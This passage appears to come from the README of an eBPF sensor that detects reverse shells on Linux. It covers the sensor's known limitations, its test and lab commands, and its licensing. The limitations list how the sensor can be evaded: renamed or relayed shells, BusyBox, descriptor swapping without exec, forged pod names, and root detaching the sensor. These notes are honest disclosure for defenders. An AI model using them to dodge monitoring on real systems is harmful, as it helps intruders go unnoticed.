- The path of an execution is the one given to `execve`, so it can be relative; the file that actually runs is identified by device and inode. Arguments are cut at 512 bytes and paths at 255, and the cut is marked.
- The arguments of processes that were already running when the sensor started are read from `/proc`, where the process itself can rewrite them, and only their first 512 bytes.
- Descriptors 0, 1 and 2 are read when a process is created, when it executes and when the sensor starts. One that changes in between is not seen until the next of those moments, so a program that puts a socket on its own descriptors and never creates a process is not detected until it runs its first program. [docs/evasion.md](docs/evasion.md)
- `run -block` stops the shell and not the attacker. A shell that already has the connection keeps its built-in commands, a copy of the shell under another name is reported and not refused, a relayed shell is not refused, and BusyBox is not. A program that an exception names is never refused, wherever it runs. [docs/evasion.md](docs/evasion.md#refusing-the-shell)
- `run -block` can refuse a script that is not an attack. A script that gives one program a connection as its input and output, `program <&3 >&3`, is refused when dash reads it, which is the `sh` of Debian and Ubuntu: dash takes the connection itself for a moment, and the detection calls that critical with or without `-block`. The script gets the status 126 and the alert names the program. An exception that names the program lets it run. [docs/detections/R1-direct-shell.md](docs/detections/R1-direct-shell.md#refusing-the-shell)
- `run -block` needs a kernel with the BPF security module active (`bpf` in `/sys/kernel/security/lsm`), which Ubuntu, among others, does not have by default. Without it the sensor does not start with `-block`, and says why. While the sensor is stopped nothing is refused.
- The two ends of a socket are reported for IPv4 and IPv6 only. Any other socket is reported by its family.
- Container context comes from the unified control group hierarchy (cgroup v2). On a machine that only uses the old hierarchies a process is not tied to its container.
- A process is tied to its container, and to its pod, by the name of its control group, which is chosen by whoever may create groups, and the names in a lineage are chosen by the processes themselves. Both say where to look; neither is proof.
- On Kubernetes the namespace, the name of a pod and the name of a container are read from the directories where the kubelet keeps the logs. Root on the node can make them up, and so can a pod that may write to `/var/log` of the node. A shell in the first moment of a container can be reported with its pod and without the name of the container. It was tried with k3s and containerd on one node, and with nothing else. [docs/kubernetes.md](docs/kubernetes.md#the-alerts)
- A process that is moved to another control group and executes nothing afterwards keeps its old group in the table.
- Run it in the host's pid namespace: process ids are those of the initial namespace, and the paths of processes that were already running are read from `/proc`.
- x86-64 and arm64 only, and the kernel must expose BTF. On arm64 the kernel must be 6.4 or newer and built with `CONFIG_DYNAMIC_FTRACE_WITH_DIRECT_CALLS`, the virtual machines of the tests are not of arm64, and what gives privileges away in the lab is not built there, so the escalations were never run on it. [What was measured on arm64](#arm64)
- An attacker who is already root can stop the sensor or detach its programs. It is a sensor, not a guarantee.

## Development

```console
$ make test                  # unit tests, no privileges needed
$ make test-vm KERNEL=6.12   # load and exercise the kernel programs in a VM
$ make test-vm-arm64 KERNEL=6.6   # a part of them on an emulated arm64 kernel
$ make lab KERNEL=6.12       # run the attack corpus, the escalations, the loads and the edits against the sensor in a VM
$ make generate              # rebuild the kernel object after touching bpf/
$ make lint
```

`make test-vm` uses [vimto](https://github.com/go-vimto/vimto) and QEMU to boot the requested kernel over the host file system; with KVM a run takes a few seconds. `make generate` and the C formatting check run inside the builder image in `build/`, so they need Docker and nothing else. See [CONTRIBUTING.md](CONTRIBUTING.md).

## Responsible use

Run attack tooling only in disposable virtual machines you own, and run the sensor only on systems you are authorised to monitor. Accessing or intercepting systems without permission is a crime in most places; in Colombia, Ley 1273 de 2009.

## License

User space is licensed under [Apache-2.0](LICENSE). The eBPF programs in `bpf/` are dual licensed `GPL-2.0-only OR BSD-2-Clause`, because the kernel only lets GPL-compatible programs call the helpers they need. The kernel module of the lab, in `test/labmodule/src`, is `GPL-2.0-only`. The headers in `bpf/include` and `bpf/vmlinux` come from other projects and keep their own licenses. [ADR 0004](docs/adr/0004-licensing.md)
